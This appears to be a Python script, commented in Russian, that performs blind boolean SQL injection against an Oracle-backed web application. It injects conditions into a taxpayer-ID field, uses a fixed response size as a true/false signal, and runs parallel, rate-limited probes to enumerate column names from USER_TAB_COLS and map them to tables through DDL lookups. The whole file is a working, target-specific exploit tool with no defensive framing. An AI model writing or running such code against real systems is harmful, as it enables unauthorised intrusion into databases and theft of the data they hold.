"""Поимённый профиль колонок схемы.

Два шага:

1. Словарь имён. Обход префиксного дерева по USER_TAB_COLS: узел — префикс,
   дети — префиксы на один символ длиннее. Проверка узла
   `EXISTS(SELECT 1 FROM USER_TAB_COLS WHERE INSTR(COLUMN_NAME,'префикс')=1)`
   означает «есть колонка, начинающаяся с префикса». Уровни обхода идут
   параллельно, поэтому по времени обход равен числу уровней, а не числу
   узлов.

2. Привязка имён к таблицам. DDL таблицы содержит имена её колонок в
   кавычках, поэтому для каждой таблицы проверяется наличие каждого
   имени из словаря: `INSTR(DBMS_METADATA.GET_DDL('TABLE','T'),'"ИМЯ"')!=0`.
   Число найденных имён сверяется с числом колонок из словаря.

Канал — условие в поле УНП в форме `100682474' AND (<cond>)--`: план
приложения остаётся на индексе UNP, ответ приходит за ~0.2 с, истина —
107 байт с //OK[.

    python3 column_names.py --alphabet     # проверка алфавита имён
    python3 column_names.py --vocab        # построить словарь имён
    python3 column_names.py --assign       # привязать имена к таблицам
"""
import json
import os
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cporacle import post_raw  # noqa: E402

DATA = '/vercel/share/v0-project/data/grp'

UNP = '100682474'
LIMIT = 100
EMPTY_OK = 107
WORKERS = 64
RATE = 200.0

UPPER = list('ABCDEFGHIJKLMNOPQRSTUVWXYZ')
LOWER = list('abcdefghijklmnopqrstuvwxyz')
DIGITS = list('0123456789')
SYMBOLS = ['_']
ALPHABET = UPPER + LOWER + DIGITS + SYMBOLS
PREFIX_DEPTH = 16   # префиксная проба помещается в поле до этой длины
NAME_DEPTH = 26     # точное имя помещается в поле до этой длины

_LOCK = threading.Lock()
_NEXT = [0.0]


def gate():
    with _LOCK:
        now = time.time()
        if _NEXT[0] < now:
            _NEXT[0] = now
        _NEXT[0] += 1.0 / RATE
        delay = _NEXT[0] - time.time()
    if delay > 0:
        time.sleep(delay)


def payload_for(cond):
    value = "%s' AND (%s)--" % (UNP, cond)
    raw = value.encode('cp1251', 'replace')
    if len(raw) > LIMIT:
        raise ValueError('payload %d B > %d B: %s' % (len(raw), LIMIT, cond))
    return raw


def truth(cond):
    """Один бит: истина — 107 байт с //OK[."""
    gate()
    st, data = post_raw(payload_for(cond))
    text = data.decode('utf-8', 'replace')
    return '//OK[' in text and len(data) == EMPTY_OK


def probe_batch(conds, workers=WORKERS):
    """Параллельный раунд проб: список условий -> список истинности."""
    with ThreadPoolExecutor(max_workers=workers) as pool:
        return list(pool.map(truth, conds))


def prefix_cond(prefix):
    """Есть ли колонка, начинающаяся с префикса."""
    return "EXISTS(SELECT 1 FROM USER_TAB_COLS WHERE INSTR(COLUMN_NAME,'%s')=1)" % prefix


def any_sub_cond(needle):
    """Есть ли колонка, содержащая подстроку."""
    return "EXISTS(SELECT 1 FROM USER_TAB_COLS WHERE INSTR(COLUMN_NAME,'%s')!=0)" % needle


def exact_name_cond(name):
    """Есть ли колонка с точным именем."""
    return "EXISTS(SELECT 1 FROM USER_TAB_COLS WHERE COLUMN_NAME='%s')" % name


def name_len_cond(low, high):
    """Есть ли колонка с именем заданной длины."""
    return "EXISTS(SELECT 1 FROM USER_TAB_COLS WHERE LENGTH(COLUMN_NAME) BETWEEN %d AND %d)" % (low, high)


def ddl_has_cond(table, name):
    """Есть ли в DDL таблицы колонка с таким именем."""
    return "INSTR(DBMS_METADATA.GET_DDL('TABLE','%s'),'\"%s\"')!=0" % (table, name)


# ---------------------------------------------------------------- алфавит

def check_alphabet():
    """Есть ли в именах колонок символы вне [A-Z0-9_]."""
    out = {}
    needles = list('abcdefghijklmnopqrstuvwxyz') + list('@#$%&*+-/.,:;!?()[]{}=<>|\\^~`') + [' ']
    conds = [any_sub_cond(n) for n in needles]
    res = probe_batch(conds)
    for needle, hit in zip(needles, res):
        if hit:
            out[needle] = True
    print('символы вне алфавита:', out or 'нет')
    return out


# ---------------------------------------------------------------- словарь

def build_vocab(start=(), out_path=None):
    """Префиксный обход USER_TAB_COLS; собирает полные имена колонок.

    Пока префикс помещается в поле, проверяется наличие колонки с таким
    началом (`INSTR(COLUMN_NAME,'префикс')=1`). Глубже префиксная проба
    не помещается, поэтому там проверяются точные имена: длинные имена
    встречаются редко, и их мало.
    """
    out_path = out_path or os.path.join(DATA, 'column_vocab.json')
    names = set()
    frontier = list(start) or ['']
    t0 = time.time()
    level = 0
    while frontier:
        conds = []
        keys = []
        for prefix in frontier:
            if len(prefix) < PREFIX_DEPTH:
                for ch in ALPHABET:
                    child = prefix + ch
                    conds.append(prefix_cond(child))
                    keys.append(child)
            else:
                for ch in ALPHABET:
                    child = prefix + ch
                    if len(child) > NAME_DEPTH:
                        continue
                    conds.append(exact_name_cond(child))
                    keys.append(child)
        res = probe_batch(conds)
        nxt = [child for child, hit in zip(keys, res) if hit]
        if len(frontier[0]) < PREFIX_DEPTH:
            exact = probe_batch([exact_name_cond(c) for c in nxt])
            for child, hit in zip(nxt, exact):
                if hit:
                    names.add(child)
        else:
            names.update(nxt)
        print('уровень %d: узлов %d, потомков %d, имён %d, %.0fs'
              % (level, len(frontier), len(nxt), len(names), time.time() - t0), flush=True)
        frontier = nxt
        level += 1
        with open(out_path, 'w', encoding='utf-8') as fh:
            json.dump({'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
                       'names': sorted(names)}, fh, ensure_ascii=False, indent=1)
    return names


# ---------------------------------------------------------------- привязка

def assign_tables(vocab, out_path=None):
    """Для каждой таблицы найти, какие имена словаря в её DDL."""
    out_path = out_path or os.path.join(DATA, 'column_assignment.json')
    inv = json.load(open(os.path.join(DATA, 'inventory.json'), encoding='utf-8'))
    tables = inv['tables']
    result = {}
    if os.path.exists(out_path):
        result = json.load(open(out_path, encoding='utf-8')).get('tables', {})
    vocab = sorted(vocab)
    t0 = time.time()
    for name in inv['tableOrder']:
        ncols = tables[name]['cols']
        if name in result and result[name].get('complete'):
            continue
        conds = [ddl_has_cond(name, v) for v in vocab]
        res = probe_batch(conds)
        found = [v for v, hit in zip(vocab, res) if hit]
        result[name] = {'names': found, 'cols': ncols, 'complete': len(found) == ncols}
        with open(out_path, 'w', encoding='utf-8') as fh:
            json.dump({'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
                       'tables': result}, fh, ensure_ascii=False, indent=1)
        print('%-18s найдено %2d из %2d  %s  %.0fs' % (name, len(found), ncols,
                                                       'ок' if len(found) == ncols else 'не хватает',
                                                       time.time() - t0), flush=True)
    return result


def main():
    arg = sys.argv[1] if len(sys.argv) > 1 else '--vocab'
    if arg == '--alphabet':
        check_alphabet()
    elif arg == '--vocab':
        build_vocab()
    elif arg == '--assign':
        path = os.path.join(DATA, 'column_vocab.json')
        vocab = json.load(open(path, encoding='utf-8'))['names']
        assign_tables(vocab)
    else:
        print(__doc__)


if __name__ == '__main__':
    main()
